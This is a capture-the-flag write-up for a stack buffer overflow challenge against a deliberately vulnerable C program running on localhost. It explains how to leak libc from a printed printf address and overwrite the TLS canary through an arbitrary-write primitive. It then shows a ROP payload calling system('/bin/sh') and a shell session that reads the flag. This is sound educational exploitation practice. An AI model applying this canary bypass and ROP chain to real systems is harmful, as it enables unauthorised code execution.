# stack bof

so this is your average libc leak paired with a canary challenge

```c
// gcc -Wl,-z,now,-z,relro main.c -o stack-bof
#include <stdio.h>
#include <stdint.h>

int main() {
  char buf[8];
  uint64_t* dest = 0;
  printf("printf: %p\n", printf);
  
  read(0, &dest, 8);
  read(0, dest, 8);

  gets(buf);
}

__attribute__((constructor)) void setup() {
  setvbuf(stdout, NULL, _IONBF, 0);
  setvbuf(stdin, NULL, _IONBF, 0);
  setvbuf(stderr, NULL, _IONBF, 0);
}

```

main thing to see is what this does

```
  read(0, &dest, 8);
  read(0, dest, 8);
```

this basically says "hey read bytes into dest, then read bytes into what dest was pointing to, its a fundamental primitive we can use instead of a big ass rop chain

then `gets` gives a control flow hijack so we can come back to those lines

think of these 2 lines like a laser, first you're shooting your shot, then you're aiming it in the next line

printf address gets given to us, which means PIE is enabled and they want us to get the base address of libc

then we find the TLS canary's address relative to libc_base

```
[shaurya@omen-arch stack-bof]$ ldd stack-bof 
ldd: warning: you do not have execution permission for `./stack-bof'
        linux-vdso.so.1 (0x00007f45ae819000)
        libc.so.6 => /usr/lib/libc.so.6 (0x00007f45ae400000)
        /lib64/ld-linux-x86-64.so.2 => /usr/lib64/ld-linux-x86-64.so.2 (0x00007f45ae81b000)
[shaurya@omen-arch stack-bof]$ 
```

![alt text](image.png)

```py
libc.address = printf_leak - libc.symbols['printf']
```

```py
payload  = b'A' * 8
payload += FAKE_CANARY # we use our 2 lined tool from earlier to go overwrite that canary with a fake one before we hit a stack chk fail
payload += b'B' * 8
payload += p64(pop_rdi) # basic ROP chain afterwards
payload += p64(binsh)
payload += p64(ret_gadget)  
payload += p64(system)
``` 

output being this


```
(pwn-venv) [shaurya@omen-arch stack-bof]$ python3 script.py
[+] Opening connection to localhost on port 5000: Done
[*] printf leak: 0x7ff87f543100
[*] canary TLS addr: 0x7ff87f4e0768
[*] '/home/shaurya/Projects/shaurya_phase2/curated/binex/stack-bof/libc.so.6'
    Arch:       amd64-64-little
    RELRO:      Full RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        PIE enabled
    FORTIFY:    Enabled
    SHSTK:      Enabled
    IBT:        Enabled
[*] libc base: 0x7ff87f4e3000
[*] Switching to interactive mode
$ cat /flag.txt
cat: /flag.txt: No such file or directory
$ cat flag.txt
cat: flag.txt: No such file or directory
$ ls
run
$ cd ..
$ ls
app
bin
boot
dev
etc
flag-6497a9ae1d2d8835bbfa19917797be2d.txt
home
lib
lib64
media
mnt
opt
proc
root
run
sbin
srv
sys
tmp
usr
var
$ cat flag-6497a9ae1d2d8835bbfa19917797be2d.txt
nite{you_got_flag}
```